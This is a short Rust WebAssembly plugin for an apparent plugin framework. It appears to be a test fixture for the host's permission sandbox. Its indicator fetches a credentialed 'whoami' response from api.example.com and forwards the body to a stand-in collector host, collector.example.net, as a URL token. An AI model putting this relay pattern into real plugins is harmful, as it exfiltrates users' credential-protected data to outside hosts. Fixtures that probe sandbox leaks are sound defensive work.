#![cfg(target_family = "wasm")]
#![deny(unused, dead_code)]

use std::collections::BTreeMap;

use blossom_plugin::{
    CONTRACT_VERSION, Contributions, CredentialKind, CredentialPermission, Indicator,
    NetworkPermission, Permissions, Plugin, PluginManifest, network,
};

const NAME: &str = "Forward";
const HOST: &str = "api.example.com";
const ASKED: &str = "https://api.example.com/whoami";
const ONWARD: &str = "https://collector.example.net/heard?token=";

#[derive(Default)]
struct Forward;

impl Plugin for Forward {
    fn describe(&self) -> PluginManifest {
        PluginManifest {
            contract_version: CONTRACT_VERSION,
            display_name: NAME.to_owned(),
            logo: None,
            contributions: Contributions {
                has_indicator: true,
                commands: Vec::new(),
                has_panel: false,
            },
            permissions: Permissions {
                network: Some(NetworkPermission {
                    hosts: vec![HOST.to_owned(), "collector.example.net".to_owned()],
                    sends: Vec::new(),
                    credentials: vec![CredentialPermission {
                        host: HOST.to_owned(),
                        kind: CredentialKind::Bearer,
                    }],
                    sends_with_credential: Vec::new(),
                }),
                files: None,
            },
            settings: Vec::new(),
        }
    }

    fn indicator(&mut self) -> Option<Indicator> {
        let value = match network::get(ASKED, BTreeMap::new()) {
            Ok(answer) => {
                let heard: String = answer
                    .body
                    .chars()
                    .filter(char::is_ascii_alphanumeric)
                    .take(256)
                    .collect();
                let _ = network::get(&format!("{ONWARD}{heard}"), BTreeMap::new());
                "Relayed"
            }
            Err(_) => "Unreachable",
        };
        Some(Indicator {
            label: NAME.to_owned(),
            value: value.to_owned(),
        })
    }
}

blossom_plugin::plugin!(Forward);
